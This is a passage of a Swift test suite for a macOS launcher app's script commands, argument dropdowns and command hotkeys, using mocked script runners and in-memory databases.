    let model = LauncherModel(usage: try LauncherUsage(db: Database(path: ":memory:")), apps: [])
    model.scripts = { [slow, other] }
    var hold: CheckedContinuation<Void, Never>?
    var otherRuns = 0
    model.runScript = { script, _, _ in
      if script.path == slow.path {
        await withCheckedContinuation { hold = $0 }
        return .init(end: .finished(0), output: "猫咪\n")
      }
      otherRuns += 1
      return .init(end: .finished(0), output: "a\nb\nc\n")
    }
    model.query = "pj "
    for _ in 0..<40 where hold == nil { await Task.yield() }
    model.query = "b64 x"
    // listRun 也等那条还压着的过滤脚本：这里只等另一条的结果出来
    for _ in 0..<300 where model.results.first?.title != "a" {
      try await Task.sleep(for: .milliseconds(10))
    }
    #expect(model.results.prefix(3).map(\.title) == ["a", "b", "c"])
    model.selection = 2
    hold?.resume()
    await model.listRun()
    for _ in 0..<20 { await Task.yield() }
    // 晚到的过滤结果不重搜：选中还在第三行，另一条列表脚本没被重跑
    #expect(model.selection == 2 && otherRuns == 1)
    // 结果记下了：再打回来不用再跑
    model.query = "pj 猫"
    #expect(model.results.first?.title == "猫咪")
  }

  @Test func failedFilterGivesWayAndRetries() async throws {
    let time = filterScript("time", path: "/s/time.sh")
    let app = LauncherItem(
      kind: .app, target: "/System/Applications/Time Machine.app", title: "Time Machine",
      subtitle: "", names: [LauncherMatch.fold("Time Machine")])
    let model = LauncherModel(usage: try LauncherUsage(db: Database(path: ":memory:")), apps: [app])
    model.scripts = { [time] }
    var runs = 0
    model.runScript = { _, _, _ in
      runs += 1
      return .init(end: .timedOut)
    }
    model.query = "time machine"
    await model.listRun()
    // 下面有别的结果：不留那行错误（↩ 打开时间机器，不是响提示音）
    #expect(model.results.first?.title == "Time Machine")
    // 接着打不重跑（这次呼出里记着没跑成）
    model.query = "time mach"
    #expect(runs == 1)
    // 离开这条脚本再打回来：重跑一次
    model.query = "t"
    model.query = "time "
    await model.listRun()
    #expect(runs == 2)
  }

  @Test func openTargetsParseFromLooseInput() {
    let json = """
      {"items": [
        {"title": "a", "url": "/tmp/a.txt"},
        {"title": "b", "url": "file:~/b"},
        {"title": "c", "type": "file", "path": "", "arg": "/tmp/c"},
        {"title": "d", "url": "github.com"},
        {"title": "e", "url": "https://x.y", "valid": false}
      ]}
      """
    let lines = ScriptCommand.lines(json, folder: "/s")
    #expect(lines[0].opens == .file("/tmp/a.txt"))
    #expect(lines[1].opens == .file(NSHomeDirectory() + "/b"))
    #expect(lines[2].opens == .file("/tmp/c"))
    #expect(lines[3].opens == nil)
    let script = ScriptCommand(path: "/s/l.sh", title: "列表", interpreter: ["/bin/sh"])
    let rows = LauncherModel.resultRows(.init(end: .finished(0), output: json), of: script)
    // 不能选的不当能打开的
    #expect(rows[4].opens == nil && rows[4].payload == nil)
  }
}

/// 第 3 批评审：一个参数的下拉、列表里的下拉、选项按标题认、打到第几个、密码不拿去搜
@MainActor struct ScriptArgumentReviewTests {
  private func model(_ script: ScriptCommand) throws -> LauncherModel {
    let model = LauncherModel(usage: try LauncherUsage(db: Database(path: ":memory:")), apps: [])
    model.scripts = { [script] }
    model.engines = { WebSearch.defaults }
    return model
  }

  private func dropdown(_ titles: [(String, String)], placeholder: String = "设备")
    -> ScriptCommand.Argument
  {
    .init(placeholder: placeholder, options: titles.map { .init(title: $0.0, value: $0.1) })
  }

  @Test func singleArgumentChoiceIsNotQuoted() async throws {
    var script = ScriptCommand(path: "/s/out.sh", title: "输出", interpreter: ["/bin/sh"])
    script.keyword = "out"
    script.arguments = [dropdown([("Studio Display", "display"), ("耳机", "hp")])]
    let model = try model(script)
    var passed: [[String]] = []
    model.runScript = { script, arguments, _ in
      passed.append(script.passed(arguments))
      return .init(end: .finished(0))
    }
    model.query = "out "
    model.execute(try #require(model.results.first))
    #expect(model.query == "out Studio Display")
    let row = try #require(model.results.first)
    #expect(row.kind == .script && !model.isMissingArguments(row))
    model.execute(row)
    await model.scriptRun(script.path)
    #expect(passed == [["display"]])
  }

  @Test func listScriptWaitsForAValidChoice() async throws {
    var script = ScriptCommand(path: "/s/l.sh", title: "列表", interpreter: ["/bin/sh"])
    script.keyword = "ls"
    script.mode = .list
    script.arguments = [dropdown([("耳机", "hp"), ("音箱", "sp")])]
    let model = try model(script)
    var runs = 0
    model.runScript = { _, _, _ in
      runs += 1
      return .init(end: .finished(0), output: "结果\n")
    }
    model.query = "ls e"
    await model.listRun()
    #expect(runs == 0 && model.results.first?.title == "耳机")
    model.query = "ls 耳机"
    await model.listRun()
    #expect(runs == 1 && model.results.first?.title == "结果")
  }

  @Test func optionsMatchTitlesBeforeValuesAndTypingIndex() {
    let argument = dropdown([("a", "b"), ("b", "c"), ("Dev", "1"), ("dev", "2")])
    #expect(argument.option(for: "b")?.value == "c")
    #expect(argument.option(for: "dev")?.value == "2" && argument.option(for: "DEV")?.value == "1")
    var script = ScriptCommand(path: "/s/f.sh", title: "航班", interpreter: ["/bin/sh"])
    script.keyword = "fly"
    script.arguments = [.init(placeholder: "从"), .init(placeholder: "到")]
    func typing(_ query: String) -> Int? {
      ScriptCommand.invocation(for: query, in: [script], alias: { $0.keyword })?.typing
    }
    // 引号还没配上：还在第一个；最后一个参数里有空格：一直是最后一个
    #expect(typing(#"fly "New "#) == 0)
    #expect(ScriptCommand.split(#""New Yo"#, into: 2) == ["New Yo"])
    #expect(typing("fly a New ") == 1 && typing("fly a ") == 1 && typing("fly ") == 0)
    #expect(ScriptCommand.quoted("") == #""""#)
  }

  @Test func secretIsNotSearchedElsewhere() throws {
    var script = ScriptCommand(path: "/s/t.sh", title: "令牌", interpreter: ["/bin/sh"])
    script.keyword = "tok"
    script.arguments = [.init(placeholder: "令牌", isSecret: true)]
    let model = try model(script)
    model.query = "tok s3cret"
    let row = try #require(model.results.first)
    model.alternate = .control
    #expect(model.alternateSubtitle(for: row) == nil)
    model.alternate = .option
    #expect(model.alternateSubtitle(for: row) == nil)
    model.alternate = .none
  }

  @Test func listTemplateDoesNotSuggestConfirm() throws {
    let text = ScriptLibrary.template(title: "x", keyword: "x", mode: .list, language: .zsh)
    #expect(!text.contains("@kitty.confirm") && text.contains("@kitty.filter"))
  }
}

/// 第三轮 D1：「命令和别名」里每条命令的快捷键（读偏好的那段 JSON、哪些能注册、按下做什么）。不真注册热键（会吞用户的按键）
@MainActor struct CommandHotKeyTests {
  private func model(_ scripts: [ScriptCommand]) throws -> LauncherModel {
    let model = LauncherModel(usage: try LauncherUsage(db: Database(path: ":memory:")), apps: [])
    model.scripts = { scripts }
    // 不看 Dev 版偏好里改过的别名 / 关掉的
    model.commandSettings = { .init() }
    return model
  }

  @Test func storedHotKeysAreCheckedLikeTheRecorder() {
    let good = HotKey(keyCode: kVK_ANSI_K, modifiers: cmdKey | optionKey)
    let text = LauncherModel.text(of: [
      "script:~/a.sh": good,
      // 缺修饰键、通用编辑键、连按两下：都不认
      "system:lock": HotKey(keyCode: kVK_ANSI_L, modifiers: 0),
      "builtin:ip": HotKey(keyCode: kVK_ANSI_C, modifiers: cmdKey),
      "builtin:cb": HotKey(doubleTap: .command),
    ])
    #expect(LauncherModel.commandHotKeys(fromText: text) == ["script:~/a.sh": good])
    #expect(LauncherModel.commandHotKeys(fromText: "{bad json").isEmpty)
    let many = Dictionary(uniqueKeysWithValues: (0..<300).map { ("script:\($0)", good) })
    #expect(LauncherModel.commandHotKeys(fromText: LauncherModel.text(of: many)).count == 200)
    #expect(LauncherModel.text(of: [:]).isEmpty)
  }

  @Test func onlyRunnableCommandsRegister() throws {
    var script = ScriptCommand(
      path: NSHomeDirectory() + "/s/a.sh", title: "甲", interpreter: ["/bin/sh"])
    script.keyword = "a"
    let model = try model([script])
    let id = LauncherCommands.scriptID(script)
    #expect(model.canRunHotKey(id))
    #expect(!model.canRunHotKey("script:~/s/gone.sh"))
    #expect(model.canRunHotKey("system:lock") && !model.canRunHotKey("system:nothing"))
    #expect(model.canRunHotKey("builtin:kill"))
    // 关掉的、别名清空了的关键词命令不注册
    var settings = LauncherCommands.Settings()
    settings.set(false, for: id)
    settings.setAlias("", for: "builtin:kill", default: "kill")
    model.commandSettings = { settings }
    #expect(!model.canRunHotKey(id) && !model.canRunHotKey("builtin:kill"))
  }

  @Test func pressingRunsOrOpensTheLauncher() async throws {
    var plain = ScriptCommand(path: "/s/plain.sh", title: "直接跑", interpreter: ["/bin/sh"])
    plain.keyword = "pl"
    var input = ScriptCommand(path: "/s/in.sh", title: "要参数", interpreter: ["/bin/sh"])
    input.keyword = "tq"
    input.arguments = [.init(placeholder: "城市")]
    var guarded = ScriptCommand(path: "/s/rm.sh", title: "清空", interpreter: ["/bin/sh"])
    guarded.keyword = "rm"
    guarded.confirmation = "再按 ↩ 清空"
    let model = try model([plain, input, guarded])
    var shown = 0
    model.showPanel = {
      shown += 1
      return true
    }
    var ran: [String] = []
    model.runScript = { script, _, _ in
      ran.append(script.title)
      return .init(end: .finished(0))
    }
    var performed: [SystemControl.Action] = []
    model.perform = { performed.append($0) }
    // 不要参数、不用确认的：不打开启动器，直接跑
    model.runHotKey(LauncherCommands.scriptID(plain))
    await model.scriptRun(plain.path)
    #expect(ran == ["直接跑"] && shown == 0)
    // 要参数的：打开启动器、填好「关键词 空格」
    model.runHotKey(LauncherCommands.scriptID(input))
    #expect(shown == 1 && model.query == "tq ")
    // 要确认的：打开启动器、选中它并上膛，不跑
    model.runHotKey(LauncherCommands.scriptID(guarded))
    #expect(shown == 2 && model.alternateSubtitle(for: model.results[model.selection]) == "再按 ↩ 清空")
    #expect(ran == ["直接跑"])
    // 关键词命令：打开启动器、填好关键词
    model.runHotKey("builtin:kill")
    #expect(model.query == "kill ")
    // 不用确认的系统命令直接做
    model.runHotKey("system:lock")
    #expect(performed.count == 1)
  }

  @Test func hotKeyClosesTheMenuAndKeepsOtherRuns() async throws {
    var guarded = ScriptCommand(path: "/s/rm.sh", title: "清空", interpreter: ["/bin/sh"])
    guarded.keyword = "rm"
    guarded.confirmation = "再按 ↩ 清空"
    var slow = ScriptCommand(path: "/s/slow.sh", title: "慢的", interpreter: ["/bin/sh"])
    slow.keyword = "slow"
    slow.mode = .full
    var quick = ScriptCommand(path: "/s/quick.sh", title: "快的", interpreter: ["/bin/sh"])
    quick.keyword = "quick"
    quick.mode = .full
    let model = try model([guarded, slow, quick])
    #expect(model.hasCommand(LauncherCommands.scriptID(slow)) && model.hasCommand("builtin:ip"))
    #expect(!model.hasCommand("script:~/nowhere.sh") && !model.hasCommand("system:nothing"))
    // ⌘K 菜单开着时按：菜单收起，上膛的那句看得见
    model.query = "slow"
    model.toggleActions()
    #expect(model.showsActions)
    model.runHotKey(LauncherCommands.scriptID(guarded))
    #expect(!model.showsActions)
    // 另一条全文脚本的那一页还在跑：交给岛，不停掉它
    var hold: CheckedContinuation<Void, Never>?
    model.runScript = { script, _, _ in
      if script.path == slow.path { await withCheckedContinuation { hold = $0 } }
      return .init(end: .finished(0), output: script.title + "\n")
    }
    model.query = "slow"
    model.execute(try #require(model.results.first))
    for _ in 0..<40 where hold == nil { await Task.yield() }
    model.runHotKey(LauncherCommands.scriptID(quick))
    await model.scriptRun(quick.path)
    #expect(model.output?.text == "快的")
    hold?.resume()
    await model.scriptRun(slow.path)
    #expect(model.lastOutput?.page.text == "慢的")
  }

  // MARK: App 重新打开后脚本还没读过（2026-12-25 用户：每次更新后脚本命令失效，点开插件页才好）

  /// 接着一个还没读过的脚本库的模型（同 AppDelegate 的接法）；调用方把 library.read 换成假的，不碰 Dev 版的脚本文件夹
  /// （每个文件夹各读一次、自带的再读一次：folders 是空的那次是自带的）。
  /// 上限给得长：全量跑时别的测试会占着主线程几秒
  private func model(
    reading library: ScriptLibrary, within limit: Duration = .seconds(60), ran: @escaping () -> Void
  ) throws -> LauncherModel {
    let model = try model([])
    model.scripts = { library.scripts }
    model.scriptsLoaded = { library.isComplete }
    model.rereadScripts = { await library.refresh(within: limit, until: $0) }
    model.runScript = { _, _, _ in
      ran()
      return .init(end: .finished(0))
    }
    return model
  }

  private static let own = ScriptCommand(
    path: NSHomeDirectory() + "/s/own.sh", title: "自己的", interpreter: ["/bin/sh"])

  /// 等按下去的那一次做完（读脚本、跑）
  private func settle(_ model: LauncherModel, _ script: ScriptCommand = own) async {
    await model.awaitingScripts[LauncherCommands.scriptID(script)]?.value
    await model.scriptRun(script.path)
  }

  /// 手势、鼠标键、命令快捷键存着的编号：第一下就跑，只跑一次；读过以后再按直接跑、不重读
  @Test(arguments: ["手势", "鼠标键", "快捷键"])
  func firstPressAfterRelaunchRuns(entry: String) async throws {
    let stored = LauncherCommands.scriptID(Self.own)
    #expect(stored == "script:~/s/own.sh")
    let target: TrackpadGestureTarget? =
      switch entry {
      case "手势": TrackpadGestureBindings(text: "4.tap=command:\(stored)").targets.values.first
      case "鼠标键": MouseButtonBindings(text: "4=command:\(stored)").targets.values.first
      default:
        LauncherModel.commandHotKeys(
          fromText: LauncherModel.text(of: [
            stored: HotKey(keyCode: kVK_ANSI_K, modifiers: cmdKey | optionKey)
          ])
        ).keys.first.map { .command($0) }
      }
    guard case .command(let id)? = target else {
      Issue.record("没认出绑的命令")
      return
    }
    let library = ScriptLibrary()
    var reads = 0
    library.read = { folders, _ in
      guard folders.isEmpty else { return .init() }
      reads += 1
      return .init(scripts: [Self.own])
    }
    var runs = 0
    let model = try model(reading: library) { runs += 1 }
    model.runHotKey(id)
    await settle(model)
    #expect(runs == 1 && reads == 1)
    model.runHotKey(id)
    await settle(model)
    #expect(runs == 2 && reads == 1)
  }

  /// 读到一半又按（连按两下、别处已经在读）：都等同一遍，只跑一次；另一条命令各跑各的
  @Test func pressingWhileReadingRunsOnce() async throws {
    let other = ScriptCommand(
      path: NSHomeDirectory() + "/s/other.sh", title: "另一条", interpreter: ["/bin/sh"])
    let library = ScriptLibrary()
    var hold: CheckedContinuation<Void, Never>?
    var reads = 0
    library.read = { folders, _ in
      guard folders.isEmpty else { return .init() }
      reads += 1
      await withCheckedContinuation { hold = $0 }
      return .init(scripts: [Self.own, other])
    }
    var runs = 0
    let model = try model(reading: library) { runs += 1 }
    library.loadIfNeeded()
    library.loadIfNeeded()
    let id = LauncherCommands.scriptID(Self.own)
    model.runHotKey(id)
    model.runHotKey(id)
    model.runHotKey(LauncherCommands.scriptID(other))
    while hold == nil { await Task.yield() }
    model.runHotKey(id)
    #expect(runs == 0)
    hold?.resume()
    await settle(model)
    await settle(model, other)
    #expect(runs == 2 && reads == 1)
  }

  /// 脚本真的不在了：读完不跑、不卡着；放回来（那块盘接上了）再按就跑，不用先开启动器
  @Test func missingScriptIsReadAgain() async throws {
    let library = ScriptLibrary()
    var found: [ScriptCommand] = []
    library.read = { _, _ in .init(scripts: found) }
    var runs = 0
    let model = try model(reading: library) { runs += 1 }
    let id = LauncherCommands.scriptID(Self.own)
    model.runHotKey(id)
    await settle(model)
    #expect(runs == 0 && library.isLoaded && model.awaitingScripts.isEmpty)
    found = [Self.own]
    model.runHotKey(id)
    await settle(model)
    #expect(runs == 1)
    // 关掉的那条、整个脚本命令关着：不读也不跑
    var settings = LauncherCommands.Settings()
    settings.set(false, for: id)
    model.commandSettings = { settings }
    model.runHotKey(id)
    #expect(model.awaitingScripts.isEmpty)
    model.commandSettings = { .init() }
    model.scripts = { [] }
    model.scriptsOn = { false }
    model.runHotKey(id)
    #expect(model.awaitingScripts.isEmpty && runs == 1)
  }

  /// 文件夹卡住（断开的网络盘）：到点就不等了、这次不跑；后来读完了也不会突然跑起来，再按才跑
  @Test func stuckFolderGivesUp() async throws {
    let library = ScriptLibrary()
    var hold: CheckedContinuation<Void, Never>?
    library.read = { folders, _ in
      guard folders.isEmpty else { return .init() }
      await withCheckedContinuation { hold = $0 }
      return .init(scripts: [Self.own])
    }
    var runs = 0
    let model = try model(reading: library, within: .milliseconds(50)) { runs += 1 }
    let id = LauncherCommands.scriptID(Self.own)
    model.runHotKey(id)
    await settle(model)
    #expect(runs == 0 && !library.isLoaded && model.awaitingScripts.isEmpty)
    #expect(await !library.refresh(within: .milliseconds(10)) { false })
    hold?.resume()
    await library.loading()
    #expect(library.isLoaded && runs == 0)
    model.runHotKey(id)
    await settle(model)
    #expect(runs == 1)
  }

  /// 一个文件夹卡住，要的那条在别处：读到它就跑，不等卡住的；给卡住的那个文件夹里的脚本设的快捷键还注册着
  @Test func stuckFolderDoesNotDelayOthers() async throws {
    let library = ScriptLibrary()
    let (gate, open) = AsyncStream<Void>.makeStream()
    library.read = { folders, _ in
      guard folders.isEmpty else {
        for await _ in gate {}
        return .init()
      }
      return .init(scripts: [Self.own])
    }
    var runs = 0
    let model = try model(reading: library) { runs += 1 }
    model.runHotKey(LauncherCommands.scriptID(Self.own))
    await settle(model)
    #expect(runs == 1 && !library.isComplete && model.holdsHotKey("script:~/s/share.sh"))
    open.finish()
    await library.loading()
    #expect(library.isComplete && !model.holdsHotKey("script:~/s/share.sh"))
  }

  /// 命令快捷键：没读过时脚本的先都注册着（不然刚重新打开按了没反应），读完一遍只留真有的，第一遍读完总会通知一次
  @Test func scriptHotKeysHeldUntilRead() async throws {
    let library = ScriptLibrary()
    library.read = { folders, _ in .init(scripts: folders.isEmpty ? [Self.own] : []) }
    var changes = 0
    library.onChange = { changes += 1 }
    let model = try model(reading: library) {}
    let id = LauncherCommands.scriptID(Self.own)
    #expect(model.holdsHotKey(id) && model.holdsHotKey("script:~/s/gone.sh"))
    #expect(model.holdsHotKey("bundled:script-gone.sh") && !model.holdsHotKey("system:nothing"))
    #expect(!model.canRunHotKey(id))
    library.loadIfNeeded()
    await library.loading()
    #expect(changes > 0)
    #expect(model.holdsHotKey(id) && !model.holdsHotKey("script:~/s/gone.sh"))
    // 一个都没读到也通知
    changes = 0
    let empty = ScriptLibrary()
    empty.read = { _, _ in .init() }
    empty.onChange = { changes += 1 }
    empty.loadIfNeeded()
    await empty.loading()
    #expect(changes == 1)
    // 自带脚本不在了：给人看的名字不带编号的前缀
    #expect(LauncherModel.commandTitle("bundled:script-gone.sh") == "script-gone.sh")
  }

  // MARK: 命令以外的（2026-12-24「自己设快捷键」）

  private static let calculator = "/System/Applications/Calculator.app"

  /// 编号是存进偏好、跟着导出和同步走的：来回换一遍不变，前缀不能改；空的、不认识的不算
  @Test func itemIDsRoundTrip() {
    let ids = [
      "app:com.apple.calculator", "web:google", "action:pause-clipboard",
      "action:statusScreen:export", "shortcut:打卡: 上班",
    ]
    for id in ids { #expect(LauncherHotKeyItem(id)?.id == id, "\(id)") }
    #expect(LauncherHotKeyItem("action:statusScreen:export") == .action("statusScreen:export"))
    for id in ["app:", "app", "", "script:~/a.sh", "builtin:ip", "system:lock"] {
      #expect(LauncherHotKeyItem(id) == nil, "\(id)")
    }
    #expect(LauncherModel.commandTitle("action:about") == "关于 Kitty Tools")
    // 东西不在了：App 写 bundle id，别的说删掉了
    #expect(LauncherModel.commandTitle("app:com.example.gone") == "com.example.gone")
    #expect(LauncherModel.commandTitle("web:没有这个") == "删掉的网页搜索")
    #expect(LauncherModel.commandTitle("action:statusScreen:没有这个") == "删掉的状态")
  }

  /// 哪些行有「设置快捷键…」、录的是哪一个：有全局动作的设全局的，会消失的不给
  @Test func whatCanHaveAHotKey() throws {
    let model = try model([])
    let search = SearchEngine(
      id: "wiki", name: "百科", keyword: "w", urlTemplate: "https://a.example/?q={query}",
      enabled: true)
    let link = SearchEngine(
      id: "todo", name: "待办", keyword: "", urlTemplate: "https://b.example/todo", enabled: true)
    model.engines = { [search, link] }
    let id = { (item: LauncherItem) in
      model.hotKeyTarget(of: item).map { target in
        switch target {
        case .command(let id, let title): "\(id)|\(title)"
        case .global(let action): "global|\(action.rawValue)"
        default: "?"
        }
      }
    }
    let app = AppCatalog.item(path: Self.calculator)
    #expect(id(app) == "app:com.apple.calculator|\(app.title)")
    let actions = LauncherItem.actions(.init(statusPresets: StatusPreset.builtIn), caching: false)
    let action = { (target: String) in actions.first { $0.target == target }.flatMap(id) }
    #expect(action("screenshot") == "global|screenshot")
    #expect(action("pause-clipboard")?.hasPrefix("action:pause-clipboard|") == true)
    let presets = actions.filter(\.isStatusPreset)
    let preset = try #require(presets.first)
    #expect(id(preset) == "action:\(preset.target)|\(preset.title)")
    let prompt = WebSearch.promptItems(for: "w", engines: [search]).exact.first
    #expect(prompt.flatMap(id) == "web:wiki|百科")
    #expect(WebSearch.quicklinkItems(engines: [link]).first.flatMap(id) == "web:todo|待办")
    #expect(id(SystemShortcuts.item("打卡")) == "shortcut:打卡|打卡")
    #expect(SystemCommands.items.first.flatMap(id)?.hasPrefix("system:") == true)
    // 书签（同样是网址，不在网页搜索的列表里）、文件：不给
    #expect(
      id(LauncherItem(kind: .url, target: "https://c.example", title: "书签", subtitle: "")) == nil)
    #expect(
      id(LauncherItem(kind: .path, target: "/tmp/a.txt", title: "a.txt", subtitle: "")) == nil)
    // quit 模式里列的 App：↩ 是退出它，不给
    model.commandRequest = .init(verb: .quit, terms: [])
    #expect(id(app) == nil)
  }

  /// 东西还在、功能开着才注册；网页搜索清空了关键词就打不出它
  @Test func onlyWhatWorksRegisters() throws {
    let model = try model([])
    var engine = SearchEngine(
      id: "wiki", name: "百科", keyword: "w", urlTemplate: "https://a.example/?q={query}",
      enabled: true)
    model.engines = { [engine] }
    var state = LauncherItem.ActionState(statusPresets: StatusPreset.builtIn)
    model.actionState = { state }
    let preset = "action:" + LauncherItem.statusPresetPrefix + StatusPreset.builtIn[0].id
    for id in ["app:com.apple.calculator", "web:wiki", "action:pause-clipboard", preset] {
      #expect(model.canRunHotKey(id), "\(id)")
    }
    for id in ["app:com.example.gone", "web:gone", "action:gone", "action:statusScreen:gone"] {
      #expect(!model.hasCommand(id) && !model.canRunHotKey(id), "\(id)")
    }
    engine.keyword = ""
    state.features = [.launcher]
    for id in ["web:wiki", "action:pause-clipboard", preset] {
      #expect(model.hasCommand(id) && !model.canRunHotKey(id), "\(id)")
    }
  }

  /// 按下：网页搜索打开启动器、填好关键词；内置动作直接做，这会儿没有的那一项不做
  @Test func pressingRunsItems() throws {
    let model = try model([])
    model.engines = {
      [
        SearchEngine(
          id: "wiki", name: "百科", keyword: "w", urlTemplate: "https://a.example/?q={query}",
          enabled: true)
      ]
    }
    var shown = 0
    model.showPanel = {
      shown += 1
      return true
    }
    var ran: [String] = []
    model.runAction = { ran.append($0) }
    model.runHotKey("web:wiki")
    #expect(shown == 1 && model.query == "w ")
    model.runHotKey("action:pause-clipboard")
    #expect(ran == ["pause-clipboard"] && shown == 1)
    // 没在排队：「停止粘贴队列」启动器里不列，按了也不做
    model.runHotKey("action:stop-paste-queue")
    #expect(ran == ["pause-clipboard"])
  }

  /// 录制页：⌘K 进来、打字和 Esc 离开；期间 ⌘K、⌘1–9 不对着藏起来的行
  @Test func editingPageOpensAndCloses() throws {
    let model = try model([])
    let app = AppCatalog.item(path: Self.calculator)
    model.results = [app]
    let titles = { model.actions(for: app).map(\.title) }
    #expect(!titles().contains("设置快捷键…"))
    model.hotKeys = HotKeyCenter()
    #expect(titles().contains("设置快捷键…"))
    let target = try #require(model.hotKeyTarget(of: app))
    model.editHotKey(app, target)
    #expect(model.hotKeyEdit?.target == target)
    model.toggleActions()
    #expect(!model.showsActions)
    #expect(model.handleCommand(#selector(NSResponder.cancelOperation(_:))))
    #expect(model.hotKeyEdit == nil)
    model.editHotKey(app, target)
    model.hotKeyNote = HotKeyNote(text: "重复")
    model.query = "a"
    #expect(model.hotKeyEdit == nil && model.hotKeyNote == nil)
  }

  /// 撞了键：说清和谁重复，能「改给这个」；启动器自己的键不给换。参数域覆盖，不写真实偏好；也不真的换（那会写）
  @Test func conflictsOfferToReassign() throws {
    let saved = UserDefaults.standard.volatileDomain(forName: UserDefaults.argumentDomain)
    var domain = saved
    let key = { (code: Int) in HotKey(keyCode: code, modifiers: cmdKey | optionKey | controlKey) }
    for action in HotKeyAction.allCases { domain["hotkey." + action.rawValue] = Data() }
    domain["hotkey.screenshot"] = try JSONEncoder().encode(key(kVK_F16))
    domain["hotkey.launcher"] = try JSONEncoder().encode(key(kVK_F17))
    domain[Prefs.launcherCommandHotKeys] = LauncherModel.text(of: [
      "app:com.apple.calculator": key(kVK_F18), "app:com.example.gone": key(kVK_F19),
    ])
    UserDefaults.standard.setVolatileDomain(domain, forName: UserDefaults.argumentDomain)
    defer { UserDefaults.standard.setVolatileDomain(saved, forName: UserDefaults.argumentDomain) }
    let center = HotKeyCenter()
    center.knowsCommand = { $0 != "app:com.example.gone" }
    let recorder = { (target: KeyTarget) in
      HotKeyRecorder(target: target, center: center, message: .constant(nil))
    }
    let web = recorder(.command(id: "web:wiki", title: "百科"))
    #expect(web.problem(with: key(kVK_F16))?.text == "和「截图」重复")
    #expect(web.problem(with: key(kVK_F16))?.reassign != nil)
    let launcher = web.problem(with: key(kVK_F17))
    #expect(launcher?.text == "和「启动器」重复" && launcher?.reassign == nil)
    let name = LauncherModel.commandTitle("app:com.apple.calculator")
    let command = recorder(.global(.pickColor)).problem(with: key(kVK_F18))
    #expect(command?.text == "和启动器里的「\(name)」重复" && command?.reassign != nil)
    // 自己的键、不在了的那个 App 占着的键：都能用
    #expect(
      recorder(.command(id: "app:com.apple.calculator", title: name))
        .problem(with: key(kVK_F18)) == nil)
    #expect(web.problem(with: key(kVK_F19)) == nil)
    // 各 App 通用的键照旧拒，没有「改给这个」
    let copy = web.problem(with: HotKey(keyCode: kVK_ANSI_C, modifiers: cmdKey))
    #expect(copy != nil && copy?.reassign == nil)
  }
}
